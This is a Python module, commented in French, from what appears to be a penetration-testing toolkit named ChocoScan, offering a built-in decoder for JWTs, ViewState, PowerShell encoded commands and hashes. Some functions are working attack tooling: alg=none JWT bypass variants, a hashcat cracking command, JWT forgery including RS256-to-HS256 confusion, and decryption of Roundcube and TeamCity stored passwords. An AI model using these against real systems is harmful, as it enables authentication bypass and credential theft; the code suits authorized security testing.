"""
Décodeur / Encodeur rapide (mini-CyberChef) intégré à ChocoScan.

Évite de quitter l'interface à chaque cookie, jeton JWT, __VIEWSTATE, commande
PowerShell -EncodedCommand, chaîne hexadécimale, hash ou timestamp Unix.
"""

from __future__ import annotations

import base64
import binascii
import datetime
import json
import re
import urllib.parse

import hashlib
import hmac

from chocoscan import hashes, nsscrypt, teamcity, wordlists

MAX_INPUT = 256 * 1024
PRINTABLE_RUN_RE = re.compile(rb"[\x20-\x7e]{4,}")


def _b64_decode_bytes(text: str) -> bytes:
    cleaned = re.sub(r"\s+", "", text or "")
    cleaned = cleaned.replace("-", "+").replace("_", "/")
    pad = (-len(cleaned)) % 4
    cleaned += "=" * pad
    try:
        return base64.b64decode(cleaned, validate=True)
    except (binascii.Error, ValueError) as e:
        raise ValueError(f"Base64 invalide : {e}") from None


def decode_jwt(token: str) -> dict:
    """Décode header et payload d'un JWT sans vérifier la signature."""
    parts = (token or "").strip().split(".")
    if len(parts) < 2 or len(parts) > 3:
        raise ValueError("Format JWT attendu : header.payload[.signature]")
    try:
        header = json.loads(_b64_decode_bytes(parts[0]).decode("utf-8"))
        payload = json.loads(_b64_decode_bytes(parts[1]).decode("utf-8"))
    except (ValueError, UnicodeDecodeError) as e:
        raise ValueError(f"JWT illisible : {e}") from None
    notes: list[str] = []
    if isinstance(header, dict):
        alg = str(header.get("alg", ""))
        if alg.lower() == "none":
            notes.append("alg=none détecté !")
        elif alg.upper().startswith("HS"):
            notes.append(f"Signature symétrique {alg} (clé secrète potentiellement testable hors ligne)")
        elif alg.upper().startswith("RS"):
            notes.append(f"Signature asymétrique {alg} (vérifier jku/kid/confusion RS256→HS256)")
        if "kid" in header:
            notes.append(f"kid présent : {header['kid']!r} (vérifier injection SQL / path traversal)")
    if isinstance(payload, dict):
        for k in ("exp", "iat", "nbf"):
            v = payload.get(k)
            if isinstance(v, (int, float)) and v > 0:
                try:
                    dt = datetime.datetime.fromtimestamp(v, tz=datetime.timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
                    notes.append(f"{k} = {dt}")
                except (OSError, OverflowError, ValueError):
                    pass
    return {
        "header": header,
        "payload": payload,
        "has_signature": len(parts) == 3 and bool(parts[2]),
        "notes": notes,
        "output": json.dumps({"header": header, "payload": payload}, indent=2, ensure_ascii=False),
    }


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _jwt_parts(token: str) -> tuple[dict, dict, list[str]]:
    parts = (token or "").strip().split(".")
    if len(parts) < 2 or len(parts) > 3:
        raise ValueError("Format JWT attendu : header.payload[.signature]")
    try:
        header = json.loads(_b64_decode_bytes(parts[0]).decode("utf-8"))
        payload = json.loads(_b64_decode_bytes(parts[1]).decode("utf-8"))
    except (ValueError, UnicodeDecodeError) as e:
        raise ValueError(f"JWT illisible : {e}") from None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("Header et payload doivent être des objets JSON")
    return header, payload, parts


# Casses essayées pour le contournement alg=none (CVE-2015-9235 et consorts) : certaines
# bibliothèques ne comparent l'algorithme qu'en minuscules, d'autres acceptent toute casse.
NONE_CASES = ("none", "None", "NONE", "nOnE")
HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
HASHCAT_JWT = 16500             # le même mode pour les trois : hashcat lit « alg » dans le jeton


def jwt_none_variants(token: str) -> list[dict]:
    """Jetons avec alg=none et sans signature, dans les casses et formes les plus souvent acceptées."""
    header, payload, _ = _jwt_parts(token)
    body = f"{_b64url(json.dumps(payload, separators=(',', ':')).encode())}"
    out = []
    for alg in NONE_CASES:
        head = _b64url(json.dumps({**header, "alg": alg}, separators=(",", ":")).encode())
        out.append({"alg": alg, "token": f"{head}.{body}", "note": "sans point final"})
    head_lower = _b64url(json.dumps({**header, "alg": "none"}, separators=(",", ":")).encode())
    out.append({"alg": "none", "token": f"{head_lower}.{body}.", "note": "avec point final (signature vide)"})
    return out


def jwt_crack_command(token: str) -> dict:
    """Prépare le cassage hors ligne du secret HMAC avec hashcat."""
    header, _, parts = _jwt_parts(token)
    alg = str(header.get("alg", "")).upper()
    if alg not in HMAC_ALGS or len(parts) != 3 or not parts[2]:
        raise ValueError(f"Signature {alg or 'absente'} : le cassage hors ligne ne vaut que pour HS256/384/512 signés")
    entry = next((e for e in wordlists.CATALOG if e["id"] == "rockyou"), None)
    wordlist = (entry and wordlists.locate(entry)) or "$WL/Passwords/Leaked-Databases/rockyou.txt"
    token = token.strip()
    return {"mode": HASHCAT_JWT, "wordlist": wordlist,
            "cmd": f"echo '{token}' > jwt.txt && hashcat -m {HASHCAT_JWT} jwt.txt {wordlist}"}


def jwt_forge(token: str, secret: str, payload_json: str = "", alg: str = "") -> dict:
    """
    Resigne un JWT avec un secret HMAC connu : secret cassé par hashcat, ou clé publique du
    serveur pour une confusion RS256 -> HS256 (force alg="HS256" dans ce cas).
    """
    header, payload, _ = _jwt_parts(token)
    if payload_json.strip():
        try:
            payload = json.loads(payload_json)
        except ValueError as e:
            raise ValueError(f"Payload JSON invalide : {e}") from None
        if not isinstance(payload, dict):
            raise ValueError("Le payload doit être un objet JSON")
    use_alg = (alg or str(header.get("alg", "")) or "HS256").upper()
    if use_alg not in HMAC_ALGS:
        raise ValueError(f"Algorithme non géré pour forger : {use_alg} (HS256, HS384 ou HS512)")
    if not secret:
        raise ValueError("Secret manquant")
    signing_input = (f"{_b64url(json.dumps({**header, 'alg': use_alg}, separators=(',', ':')).encode())}."
                     f"{_b64url(json.dumps(payload, separators=(',', ':')).encode())}")
    sig = hmac.new(secret.encode("utf-8", "surrogateescape"), signing_input.encode(), HMAC_ALGS[use_alg]).digest()
    return {"token": f"{signing_input}.{_b64url(sig)}"}


def inspect_viewstate(raw: str) -> dict:
    """Décode un __VIEWSTATE ASP.NET en Base64, signale la présence probable d'un HMAC et extrait les chaînes."""
    cleaned = urllib.parse.unquote((raw or "").strip())
    data = _b64_decode_bytes(cleaned)
    header_hex = data[:4].hex()
    is_v2 = data[:2] == b"\xff\x01"
    strings = [m.group(0).decode("ascii", "replace") for m in PRINTABLE_RUN_RE.finditer(data)][:60]
    notes: list[str] = []
    if is_v2:
        notes.append("En-tête LosFormatter ASP.NET v2 détecté (0xff01).")
    else:
        notes.append(f"En-tête binaire : 0x{header_hex} (peut être chiffré ou non standard).")
    if len(data) >= 24:
        notes.append(f"Taille décodée : {len(data)} octets (si signé HMAC-SHA1/SHA256, les 20–32 derniers octets sont le MAC ; teste avec badsecrets).")
    return {
        "size": len(data),
        "is_losformatter": is_v2,
        "strings": strings,
        "notes": notes,
        "output": "\n".join(strings) if strings else data.hex(),
    }


_RC_USER_RE = re.compile(r'(?:^|;)username\|s:\d+:"([^"]*)"')
_RC_PASS_RE = re.compile(r'(?:^|;)password\|s:\d+:"([^"]*)"')


def roundcube_decrypt(text: str, des_key: str) -> dict:
    """Mot de passe IMAP d'une session Roundcube déchiffré avec la `des_key` de config.inc.php
    (DES-EDE3-CBC par défaut, IV de 8 octets en tête, chiffré avec `openssl_encrypt`/PKCS7).

    Accepte soit le champ chiffré seul (base64), soit toute la ligne de session PHP
    (`...;password|s:88:"<chiffré>";...`), dont on tire aussi l'utilisateur s'il est présent.
    """
    key = (des_key or "").strip().encode("utf-8")
    if len(key) != 24:
        raise ValueError("Donne la des_key de config.inc.php (24 caractères, DES-EDE3-CBC)")
    value, user = (text or "").strip(), ""
    session = _maybe_session(value)
    if session is not None:
        m = _RC_PASS_RE.search(session)
        if not m:
            raise ValueError("Pas de champ « password » dans cette session")
        value = m.group(1)
        mu = _RC_USER_RE.search(session)
        user = mu.group(1) if mu else ""
    data = _b64_decode_bytes(value)
    if len(data) < 16 or len(data) % 8:
        raise ValueError("Ce n'est pas un mot de passe de session Roundcube chiffré")
    plain = nsscrypt.decrypt_cbc(nsscrypt.TripleDES(key), data[:8], data[8:])
    n = plain[-1]                                       # bourrage PKCS7 : il trahit une mauvaise clé
    if not 1 <= n <= 8 or n == len(plain) or plain[-n:] != bytes([n]) * n:
        raise ValueError("Déchiffrement impossible : mauvaise clé, ou valeur tronquée")
    try:
        plain = plain[:-n].decode("utf-8")
    except UnicodeDecodeError:
        raise ValueError("Résultat illisible : mauvaise clé") from None
    return {"output": plain, "notes": [f"Utilisateur : {user}"] if user else []}


_RC_SESSION_SHAPE = re.compile(r'\w\|[sib]:\d*:?"?[^;]{0,500};')


def _maybe_session(value: str) -> str | None:
    """Session PHP décodée (texte, ou base64 d'un `_SESSION` entier collé), sinon None."""
    if _RC_SESSION_SHAPE.search(value):
        return value
    try:
        decoded = _b64_decode_bytes(value).decode("utf-8")
    except (ValueError, UnicodeDecodeError):
        return None
    return decoded if _RC_SESSION_SHAPE.search(decoded) else None


def transform(op: str, text: str, secret: str = "", payload: str = "", alg: str = "") -> dict:
    """Applique une opération d'encodage/décodage/inspection sur `text`."""
    raw = str(text or "")
    if len(raw) > MAX_INPUT:
        raise ValueError(f"Entrée trop longue ({MAX_INPUT // 1024} Ko max)")
    op = (op or "").strip().lower()

    if op == "b64_encode":
        return {"op": op, "output": base64.b64encode(raw.encode("utf-8")).decode("ascii"), "notes": []}
    if op == "b64_decode":
        data = _b64_decode_bytes(raw)
        return {"op": op, "output": data.decode("utf-8", "replace"), "notes": [f"{len(data)} octet(s)"]}
    if op == "ps_b64_encode":
        out = base64.b64encode(raw.encode("utf-16le")).decode("ascii")
        return {"op": op, "output": out, "notes": ["UTF-16LE (pour powershell -EncodedCommand)"]}
    if op == "ps_b64_decode":
        data = _b64_decode_bytes(raw)
        return {"op": op, "output": data.decode("utf-16le", "replace"), "notes": ["Décodé depuis UTF-16LE"]}
    if op == "url_encode":
        return {"op": op, "output": urllib.parse.quote(raw, safe=""), "notes": []}
    if op == "url_decode":
        return {"op": op, "output": urllib.parse.unquote(raw), "notes": []}
    if op == "hex_encode":
        return {"op": op, "output": raw.encode("utf-8").hex(), "notes": []}
    if op == "hex_decode":
        cleaned = re.sub(r"[^0-9a-fA-F]", "", re.sub(r"(?i)(?:0x|\\x)", "", raw))
        if len(cleaned) % 2:
            raise ValueError("Chaîne hexadécimale de longueur impaire")
        data = bytes.fromhex(cleaned)
        return {"op": op, "output": data.decode("utf-8", "replace"), "notes": [f"{len(data)} octet(s)"]}
    if op == "jwt":
        res = decode_jwt(raw)
        return {"op": op, **res}
    if op == "jwt_none":
        return {"op": op, "output": "", "notes": [], "variants": jwt_none_variants(raw)}
    if op == "jwt_crack":
        return {"op": op, **jwt_crack_command(raw), "output": "", "notes": []}
    if op == "jwt_forge":
        return {"op": op, **jwt_forge(raw, secret, payload, alg), "notes": []}
    if op == "viewstate":
        res = inspect_viewstate(raw)
        return {"op": op, **res}
    if op == "roundcube":
        return {"op": op, **roundcube_decrypt(raw, secret)}
    if op == "teamcity":
        found = teamcity.accounts(raw)
        if not found:
            raise ValueError("Mot de passe illisible : ce serveur a une clé personnalisée, ou la valeur est tronquée"
                             if "zxx" in raw else "Colle une valeur « zxx… », ou le fichier de TeamCity qui la contient")
        return {"op": op, "output": "\n".join(f"{user} : {secret}" if user else secret for user, secret in found), "notes": []}
    if op == "hash":
        mode, label = hashes.detect(raw.strip())
        note = f"Mode hashcat : -m {mode}" if mode is not None else "Aucun mode hashcat identifié"
        return {"op": op, "output": f"{label} ({note})", "mode": mode, "label": label, "notes": [note]}
    if op == "timestamp":
        s = raw.strip()
        if re.fullmatch(r"-?\d{9,13}", s):
            try:
                ts = int(s) / (1000.0 if len(s.lstrip("-")) >= 12 else 1.0)
                dt = datetime.datetime.fromtimestamp(ts, tz=datetime.timezone.utc)
            except (OSError, OverflowError, ValueError):
                raise ValueError("Timestamp hors plage valide") from None
            return {"op": op, "output": dt.strftime("%Y-%m-%d %H:%M:%S UTC"), "notes": [f"Unix : {int(ts)}"]}
        try:
            dt = datetime.datetime.fromisoformat(s.replace("Z", "+00:00"))
            if dt.tzinfo is None:
                dt = dt.replace(tzinfo=datetime.timezone.utc)
            ts_int = int(dt.timestamp())
            return {"op": op, "output": str(ts_int), "notes": [dt.isoformat()]}
        except (OSError, OverflowError, ValueError):
            raise ValueError("Donne un timestamp Unix (ex : 1735000000) ou une date ISO (ex : 2026-12-21T12:00:00Z)") from None
    raise ValueError(f"Opération inconnue : {op}")
